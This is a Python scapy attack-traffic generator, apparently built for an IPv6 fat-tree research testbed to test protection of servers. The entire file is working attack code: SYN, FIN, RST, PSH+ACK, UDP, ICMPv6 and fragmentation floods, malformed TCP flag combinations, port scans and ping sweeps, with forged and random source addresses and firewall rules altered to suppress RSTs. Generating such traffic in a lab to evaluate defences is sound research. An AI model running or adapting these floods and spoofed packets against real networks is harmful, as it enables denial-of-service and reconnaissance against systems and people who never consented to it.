"""Extra attack traffic (scapy, IPv6, L2) from one host at one server.
  python3 attack_extra.py <victim_ipv6> --mode anomaly|fin|rst|scan [--count N] [--rate pps]

  anomaly  illegal flag combos, cycling NULL, XMAS (FIN+PSH+URG), SYN+FIN, SYN+RST
  fin      FIN+ACK flood (FINs for connections that never existed)
  rst      RST flood
  scan     SYN port scan: one SYN to each of --count ports (starting at 1000, never 80)
  synip    SynonymousIP flood: SYNs whose SOURCE address is forged to be the victim [EXTRA-SYNIP]
  frag     fragmentation flood: IPv6 fragments, cycling inner TCP-ACK / UDP / ICMP echo   [EXTRA-L3]
  udp      UDP flood (64-byte payload, varying dst port)                                   [EXTRA-L3]
  icmp     ICMPv6 echo-request flood                                                        [EXTRA-L3]
  sweep    ping sweep: echo requests round-robin over ALL protected servers (victim ignored) [EXTRA-L3]
  pshack   PSH+ACK flood with a small payload and NO handshake (out-of-connection data)   [PSHACK]
  (--count = packets sent; for frag = fragments, ~3 per original packet)

Same plumbing as lib/attack.py (victim MAC from IPv6, own MAC/IP from the iface,
kernel RSTs dropped). lib/attack.py itself is untouched.
"""
import re, time, argparse, subprocess
from scapy.all import Ether, IPv6, TCP, sendp
from scapy.all import UDP, ICMPv6EchoRequest, IPv6ExtHdrFragment, Raw, fragment6   # [EXTRA-L3]
import logging; logging.getLogger("scapy.runtime").setLevel(logging.ERROR)

L3_MODES = ('frag', 'udp', 'icmp', 'sweep')                                       # [EXTRA-L3]
ap = argparse.ArgumentParser()
ap.add_argument('victim')
ap.add_argument('--mode', required=True,
                choices=['anomaly', 'fin', 'rst', 'scan', 'synip', 'pshack'] + list(L3_MODES))  # [EXTRA-SYNIP] [EXTRA-L3] [PSHACK]
ap.add_argument('--count', type=int, default=400)
ap.add_argument('--rate', type=float, default=0.0)      # 0 = as fast as possible
ap.add_argument('--spoof', action='store_true')         # [NCSPOOF] [BITMAP] random source per packet
a = ap.parse_args()
vmac = f"aa:00:00:00:00:{int(a.victim.split(':')[-1], 16):02x}"

subprocess.run(['sysctl', '-w', 'net.ipv6.conf.all.disable_ipv6=0'], capture_output=True)
subprocess.run(['ip6tables', '-F', 'OUTPUT'], capture_output=True)
subprocess.run(['ip6tables', '-A', 'OUTPUT', '-p', 'tcp', '--tcp-flags', 'RST', 'RST', '-j', 'DROP'],
               capture_output=True)
link = subprocess.run(['ip', 'link'], capture_output=True, text=True).stdout
iface = next((m.group(1) for l in link.split('\n') if (m := re.search(r'\d+:\s+(h\d+-eth\d+)', l))), None)
mac = re.search(r'link/ether ([0-9a-f:]+)',
                subprocess.run(['ip', 'link', 'show', iface], capture_output=True, text=True).stdout).group(1)
a6 = subprocess.run(['ip', '-6', 'addr', 'show', iface], capture_output=True, text=True).stdout
src = (re.search(r'inet6 (2001[0-9a-f:]+)/', a6) or [None, '2001:1:1::1'])[1]

ANOMALIES = ['', 'FPU', 'SF', 'SR']                     # NULL, XMAS, SYN+FIN, SYN+RST


def src6():                                               # [BITMAP] forged source per packet if --spoof
    import random
    return (f"2001:1:1::{random.randint(1, 0xffff):x}:{random.randint(0, 0xffff):x}"
            if a.spoof else src)


def packet(i):
    if a.mode == 'anomaly': flags, dport = ANOMALIES[i % 4], 80
    elif a.mode == 'fin':   flags, dport = 'FA', 80
    elif a.mode == 'rst':   flags, dport = 'R', 80
    elif a.mode == 'synip': flags, dport = 'S', 80                # [EXTRA-SYNIP] SYN, src = victim
    elif a.mode == 'pshack':                                      # [PSHACK] data push, no connection
        return (Ether(src=mac, dst=vmac) / IPv6(src=src6(), dst=a.victim) /           # [BITMAP] src6
                TCP(sport=20000, dport=80, flags='PA', seq=5000 + 64 * i, ack=1) / (b'x' * 64))
    else:                   flags, dport = 'S', 1000 + i          # scan: a new port every probe
    s6 = a.victim if a.mode == 'synip' else src6()                # [EXTRA-SYNIP] [BITMAP] forged source
    return (Ether(src=mac, dst=vmac) / IPv6(src=s6, dst=a.victim) /
            TCP(sport=20000, dport=dport, flags=flags, seq=5000 + i, ack=1 if 'A' in flags else 0))


def mac_of(ip6):                                          # host MAC from its IPv6 (testbed rule)
    return f"aa:00:00:00:00:{int(ip6.split(':')[-1], 16):02x}"


def build_l3():                                           # [EXTRA-L3] non-TCP attacks
    L2 = lambda dst6: Ether(src=mac, dst=mac_of(dst6))
    import random                                         # [NCSPOOF] forged source per packet
    S = (lambda: f"2001:1:1::{random.randint(1, 0xffff):x}:{random.randint(0, 0xffff):x}") \
        if a.spoof else (lambda: src)
    out, i = [], 0
    if a.mode == 'frag':                                  # big packet -> ~3 fragments each
        while len(out) < a.count:
            inner = [TCP(sport=20000, dport=80, flags='A', seq=i),
                     UDP(sport=20000, dport=5000),
                     ICMPv6EchoRequest(id=1, seq=i)][i % 3]
            big = IPv6(src=S(), dst=a.victim) / IPv6ExtHdrFragment(id=i + 1) / inner / Raw(b'x' * 1200)
            out += [L2(a.victim) / f for f in fragment6(big, 500)]
            i += 1
        return out[:a.count]
    if a.mode == 'udp':
        return [L2(a.victim) / IPv6(src=S(), dst=a.victim) /
                UDP(sport=20000, dport=5000 + n % 100) / Raw(b'x' * 64) for n in range(a.count)]
    if a.mode == 'icmp':
        return [L2(a.victim) / IPv6(src=S(), dst=a.victim) /
                ICMPv6EchoRequest(id=1, seq=n) / Raw(b'x' * 56) for n in range(a.count)]
    import sys, os                                        # sweep: every protected server
    sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
    import fattree as ft
    servers = [ft.HOST_BY_NAME[s]['ipv6'] for s in ft.SERVERS]
    return [L2(servers[n % len(servers)]) / IPv6(src=src, dst=servers[n % len(servers)]) /
            ICMPv6EchoRequest(id=2, seq=n) for n in range(a.count)]


# Build every packet first, then send them all through ONE socket. (v1 called sendp()
# per packet = a new socket each time -> only ~8 pkt/s with 12 attackers, so the
# "flood" never was one -- see weekly report week 37.)
pkts = build_l3() if a.mode in L3_MODES else [packet(i) for i in range(a.count)]   # [EXTRA-L3]
inter = 0.0 if a.rate <= 0 else 1.0 / a.rate
t0 = time.time()
sendp(pkts, iface=iface, inter=inter, verbose=0)
dt = time.time() - t0
print(f"[attack_extra] {a.mode}: {src} -> {a.victim}: {a.count} pkts in {dt:.1f}s "
      f"({a.count / max(dt, 1e-3):.0f} pkt/s)")
